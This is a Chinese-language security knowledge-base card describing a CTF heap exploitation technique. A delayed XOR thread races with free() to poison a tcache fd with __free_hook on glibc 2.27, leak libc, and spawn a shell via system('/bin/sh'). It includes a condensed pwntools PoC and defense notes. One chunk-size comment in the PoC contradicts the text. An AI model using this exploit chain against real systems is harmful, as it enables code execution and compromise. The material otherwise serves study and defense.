---
id: binary-pwn-heap-thread-sleep-xor-uaf-tcache-fd-poison
title: run 线程 sleep 后 XOR 写块内容：主线程在窗口内 free，延迟 XOR 把可控 key 写进已释放块 fd 完成 tcache 投毒
type: scenario
domain: binary
path: binary/pwn/heap
technique: thread-delayed-xor-uaf-tcache-fd-poison
tags:
- pwn
- heap
- race-condition
- uaf
- tcache
- free-hook
- multithread
- glibc-2.27
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1266
  verified_at: '2026-12-14T18:50:52+08:00'
  notes: 已对照原文与图16-21核对：malloc 固定 0xA0（chunk 0xb0）、free 后置空、run 创建线程传块指针并 sleep(1)、start_routine 读 key 后 sleep(3) 再 *(a1+i)^=key 并 puts/done；主线程窗口内 free 使 fd=NULL，key=__free_hook 异或后投毒，两次 malloc 第二次返回 hook 写 system，与原文 exp 一致。修正：泄露源块为 0xa0 请求（chunk 0xb0），原卡 0x100 级表述已改正。原文未明确受影响版本，未设 affected_versions。未验证点：未复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-thread-sleep-xor-uaf-tcache-fd-poison/
draft: false
kb_aliases:
- 条件竞争 UAF 写
- sleep 窗口 free 竞态
- XOR key 注入 fd
- 延迟线程写已释放块
- 竞争条件 tcache 投毒
- key=0 泄 libc
---

## 一句话结论

菜单题的 `run(index,key)` 会创建线程：线程读入 key 后 `sleep(3)`，醒来把块内容逐字节 XOR key 再打印；主线程可以在 3 秒窗口内 `free` 同一块，等线程醒来时它的 XOR 就写到了已释放块上——tcache 空闲块此时 `fd=NULL`，用 `key=__free_hook` 一异或即把 fd 改成 `__free_hook`，随后两次 malloc 让第二次返回 hook 写入 `system`，free 含 `/bin/sh` 的块即可 getshell；key=0 时 XOR 不改变内容，还能直接打印块内残留的 `main_arena` 指针泄露 libc。

## 原理

- **线程与竞态窗口**：`run(index,key)` 校验索引后 `pthread_create(start_routine, chunk[index])`；`start_routine` 读 key、`sleep(3)`，然后 `for(i=0;i<=19;++i) *(chunk+i) ^= key; puts(chunk); puts("done")`。主线程在 sleep 期间可以继续操作菜单，`free(index)` 与线程的 XOR 形成"释放后写"竞态（TOCTOU 式的 UAF 写）。
- **为什么能投毒 tcache**：块被 free 进 tcache 时 `tcache_put` 会把它的 `fd` 写成当前链表头（bin 为空时为 NULL）。线程醒来后的 XOR 直接作用于这块内存：`fd_new = fd_old ^ key`。取 `key = __free_hook` 且 `fd_old = 0`，则 `fd_new = __free_hook`——不需要任何 UAF 读改写接口，只靠延迟 XOR 完成 tcache fd 注入。
- **时序保证**：主线程先发 `run`，再在 3 秒内发 `free`；线程打印 `done` 表示 XOR 已执行完毕，此时 tcache 链已被投毒，再做后续分配。
- **泄露**：`key=0` 时 XOR 是恒等操作，线程直接把块内容打印出来；先让一个 0xa0 请求（chunk 0xb0）的块落入 unsorted bin，再把它分配到某个索引并 `run(idx,0)`，即可打印 `main_arena` 指针，减偏移得 libc base。
- **收尾**：投毒后两次 `malloc`：第一次拿回被投毒的块本身，第二次返回 `__free_hook`；分别写入 `/bin/sh` 与 `system`，最后 free 含 `/bin/sh` 的块触发 `system("/bin/sh")`。
- **附加漏洞**：malloc 的索引只做上界检查或完全未检查（原文提到"idx 下标没有检查，意味着有负数的机会"），负数索引可越界访问指针数组，属另一可利用点，本链未使用。

## 触发条件

- 多线程菜单题：存在"延迟一段时间后对块内容做原地变换/输出"的功能线程，且变换参数（key）用户可控。
- 主线程在窗口期内可 free 同一索引（free 后指针置空也不影响，因为线程持有的是先前传入的块指针）。
- glibc 2.27 级 tcache（无 key/safe-linking）、`__free_hook` 存在。
- 有输出能力（线程的 puts 或程序 show）用于泄露。

## 利用步骤

1. 申请若干 0xa0 请求（chunk 0xb0）的块；释放 7 个填满 tcache，再释放 1 个进入 unsorted bin 作为泄露源。
2. 重新申请填回 tcache，把 unsorted 块分配到目标索引；`run(idx,0)` 触发线程，key=0 打印块内 `main_arena` 指针，算 libc base。
3. 选一个 tcache 为空的尺寸类，`run(victim, __free_hook)` 启动线程。
4. 在 3 秒窗口内 `free(victim)`，使该块进入空 tcache 且 `fd=NULL`；等线程打印 `done`，`fd` 已被异或成 `__free_hook`。
5. 两次 `malloc`：第一次返回 victim 块，第二次返回 `__free_hook`；分别写 `/bin/sh` 与 `system`。
6. free 含 `/bin/sh` 的块触发 `system("/bin/sh")`。

## PoC

```python
# 精简自原文 exp（Python2 + pwntools），顺序与时序按原文
for i in range(10): malloc(i, '/bin/sh\x00')
for i in range(7): free(i)          # 填满 0x110 tcache
free(7)                             # 进 unsorted bin
for k in range(7): malloc(k, '/bin/sh\x00')
malloc(10, 'aaaaaaaa')
fun(10, 0)                          # key=0：线程 sleep 后原样打印 -> 泄 main_arena
ru('aaaaaaaa'); malloc_hook = u64(rc(6).ljust(8, '\x00')) - 96 - 0x10
libc_base = malloc_hook - libc.symbols['__malloc_hook']
free_hook = libc_base + libc.symbols['__free_hook']
system = libc_base + libc.symbols['system']

malloc(11, '\x00'*8)
fun(11, free_hook)                  # 线程 sleep(3) 后 XOR key=__free_hook
free(11)                            # 窗口内 free：fd=NULL ^ free_hook = free_hook
ru('done')                          # 线程完成，tcache fd 已投毒
malloc(11, '/bin/sh\x00')
malloc(12, p64(system))             # 第二次分配返回 __free_hook
free(11)                            # system('/bin/sh')
```

## 变体与关联

- 与库内多线程堆竞态卡（edit 取 size 后 sleep 再按旧尺寸 strncpy 的快照 TOCTOU、file_read 检查后 sleep 再 open 的共享 buf 竞态）同属"sleep 放大竞态窗口"，但本卡的写原语是**延迟线程对已释放块的原地 XOR**，把可控 key 直接注入 tcache fd，机制不同。
- 变体：变换函数换成加法/减法/字节置换同样成立，只要参数可控且作用在 fd 字段；若线程在 free 前完成，则不会命中，需要按 `done` 输出同步时序。
- glibc 2.29+ tcache key 检查、2.32+ safe-linking 会改变 fd 语义，需要相应调整（先泄堆地址或改走 fastbin）。

## 检测与防御

- 线程持有块指针期间禁止主线程 free 同一索引（引用计数/加锁/句柄失效检查）；free 后把指针置空并不能阻止已传入线程的指针。
- 敏感原地变换前校验块仍处于已分配状态；对 `pthread_create` 传入的对象加生命周期管理。
- 升级 glibc 获得 tcache key/safe-linking 保护；开启 ASLR/PIE 增加泄露难度。
